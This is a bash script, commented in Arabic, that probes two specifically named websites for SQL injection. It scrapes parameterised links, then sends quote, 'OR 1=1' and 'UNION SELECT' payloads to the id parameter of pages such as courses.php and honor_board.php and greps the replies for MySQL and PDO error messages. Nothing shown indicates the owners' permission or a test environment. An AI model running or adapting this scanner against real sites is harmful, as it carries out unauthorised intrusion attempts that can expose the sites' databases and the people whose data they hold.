#!/bin/bash
SITE="https://mohamed-saad-elmomaiz.com"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

echo "=== 1. البحث عن روابط فيها باراميترات في الموقع ==="
curl -s -A "$UA" "$SITE" | grep -oE 'href="[^"]+\?[^"]+"' | cut -d'"' -f2 | sort -u | head -10

echo -e "\n=== 2. ضرب الروابط المحتملة بحقن SQL (GET) ==="
# نضرب الروابط المعروفة اللي تاخذ ID
for page in "courses.php" "honor_board.php" "course.php" "index.php"; do
  for payload in "'" "' OR 1=1 --" "' UNION SELECT 1,2,3 --"; do
    echo "--- جاري فحص: /$page?id=$payload ---"
    # نرسل الطلب ونتحقق من الأخطاء
    RESP=$(curl -s -A "$UA" "$SITE/$page?id=$payload")
    if echo "$RESP" | grep -iE "SQL syntax|mysqli|PDOException|Warning.*mysql|Fatal error" > /dev/null; then
       echo "[!] ثغرة SQLi محتملة في $page !!!"
       echo "$RESP" | grep -iE "SQL syntax|mysqli|PDOException|Warning.*mysql" | head -3
    fi
  done
done

echo -e "\n=== 3. فحص الموقع الثاني بنفس الطريقة ==="
SITE2="https://ahmed-fadl.com"
for page in "courses.php" "index.php"; do
  for payload in "'" "' OR 1=1 --"; do
    echo "--- جاري فحص: $SITE2/$page?id=$payload ---"
    RESP2=$(curl -s -A "$UA" "$SITE2/$page?id=$payload")
    if echo "$RESP2" | grep -iE "SQL syntax|mysqli|PDOException|Warning.*mysql" > /dev/null; then
       echo "[!] ثغرة SQLi في الموقع الثاني $page !!!"
       echo "$RESP2" | grep -iE "SQL syntax|mysqli|PDOException" | head -3
    fi
  done
done
